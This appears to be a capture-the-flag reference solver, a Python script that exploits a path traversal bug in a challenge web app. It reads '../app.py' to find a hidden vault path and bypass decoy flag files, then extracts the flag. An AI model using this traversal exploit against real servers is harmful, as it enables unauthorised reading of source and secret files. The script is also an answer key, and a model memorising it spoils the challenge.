#!/usr/bin/env python3
"""Reference solver for VICE SIGNAL 99.6: DEAD AIR.

Vulnerability: path traversal / arbitrary file read in the archive tape player.
    GET /transmission/archive/play?tape=<name>
reads <tapes_dir>/<name> with no sanitisation, so `../` escapes the directory.

Anti-automation twist: every obvious flag path (flag.txt, challenge/flag.txt,
/tmp/flag.txt, ...) is a DECOY whose token is byte-for-byte in the real flag's
format. The real flag lives only in the operator vault at a non-guessable path.
So the correct solve is NOT "grab ../flag.txt" -- it is:

  1. Use the file-read bug to read the app's own source (../app.py).
  2. Find the MASTER_ARCHIVE constant -> the real vault path.
  3. Read that path through the same bug.

Usage: python3 solve.py [base_url]
"""
import re
import sys

import requests


def play(base, tape, timeout=10):
    r = requests.get(f"{base}/transmission/archive/play", params={"tape": tape}, timeout=timeout)
    return r.text


def main():
    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:5000"

    # 1. Read the application source through the traversal bug.
    source = play(base, "../app.py")
    if "MASTER_ARCHIVE" not in source:
        print("could not read app source via traversal; response was:")
        print(source[:500])
        sys.exit(1)

    # 2. Parse the real vault path out of the MASTER_ARCHIVE constant, e.g.
    #    MASTER_ARCHIVE = os.path.join(BASE_DIR, "vault", "8f21c9d4", "tx0996_master.tape")
    m = re.search(r'MASTER_ARCHIVE\s*=\s*os\.path\.join\(([^)]*)\)', source)
    if not m:
        print("found MASTER_ARCHIVE but could not parse its path")
        sys.exit(1)
    parts = re.findall(r'"([^"]+)"', m.group(1))      # ['vault', '8f21c9d4', 'tx0996_master.tape']
    rel_path = "/".join(parts)
    print(f"[*] real master archive path: {rel_path}", file=sys.stderr)

    # 3. Read the real flag from the vault (../ out of the tapes/ directory).
    body = play(base, "../" + rel_path)
    flag_match = re.search(r"ARC\{[^}]+\}", body)
    if not flag_match:
        print("flag not found at vault path; response was:")
        print(body[:500])
        sys.exit(1)
    print(flag_match.group(0))


if __name__ == "__main__":
    main()
